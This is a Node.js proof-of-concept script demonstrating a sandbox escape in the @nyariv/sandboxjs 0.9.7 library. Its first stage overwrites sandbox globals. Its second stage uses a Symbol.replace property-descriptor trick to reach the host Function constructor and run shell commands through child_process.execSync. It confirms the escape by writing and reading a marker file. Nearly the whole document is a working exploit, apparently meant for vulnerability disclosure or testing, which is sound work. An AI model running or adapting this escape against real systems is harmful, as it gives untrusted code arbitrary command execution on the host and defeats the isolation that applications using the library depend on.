import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.SANDBOXJS_DIR;
if (!packageDir || !existsSync(join(packageDir, "package.json"))) {
  console.error("Set SANDBOXJS_DIR to the extracted @nyariv/sandboxjs@0.9.7 package");
  process.exit(1);
}
const require = createRequire(join(packageDir, "package.json"));
const Sandbox = require(packageDir).default;

const lab = mkdtempSync(join(tmpdir(), "sandboxjs-escape-"));
const marker = join(lab, "escaped.txt");
try {
  console.log(`process-before=${new Sandbox().compile("return typeof process")({}).run()}`);
  try {
    new Sandbox().compile("return Object.getPrototypeOf(Object)")({}).run();
    console.log("direct-object-static=allowed");
  } catch (error) {
    console.log(`direct-object-static=${error.constructor.name}: ${error.message}`);
  }

  const stage2 = `
    const o = {};
    const desc = getOwnPropertyDescriptor(getPrototypeOf(Object), 'constructor');
    defineProperty(o, Symbol.replace, desc);
    const hostFn = 'x'.replace(o, 'return process.getBuiltinModule("child_process").execSync(${JSON.stringify(
      `id; echo SANDBOXJS_ESCAPED > ${marker}`,
    )}).toString()');
    return hostFn();
  `;
  try {
    new Sandbox().compile(stage2)({}).run();
    console.log("fresh-stage2=allowed");
  } catch (error) {
    console.log(`fresh-stage2=${error.constructor.name}: ${error.message}`);
  }

  const sandbox = new Sandbox();
  const stage1 = sandbox
    .compile(
      `
    globalThis.getPrototypeOf = 0;
    globalThis.getOwnPropertyDescriptor = 0;
    globalThis.defineProperty = 0;
    return 'staged';
  `,
    )({})
    .run();
  console.log(`stage1=${stage1}`);
  const hostOutput = sandbox.compile(stage2)({}).run();
  console.log(`stage2=${hostOutput.trim()}`);
  console.log(`marker=${readFileSync(marker, "utf8").trim()}`);
} finally {
  rmSync(lab, { recursive: true, force: true });
}
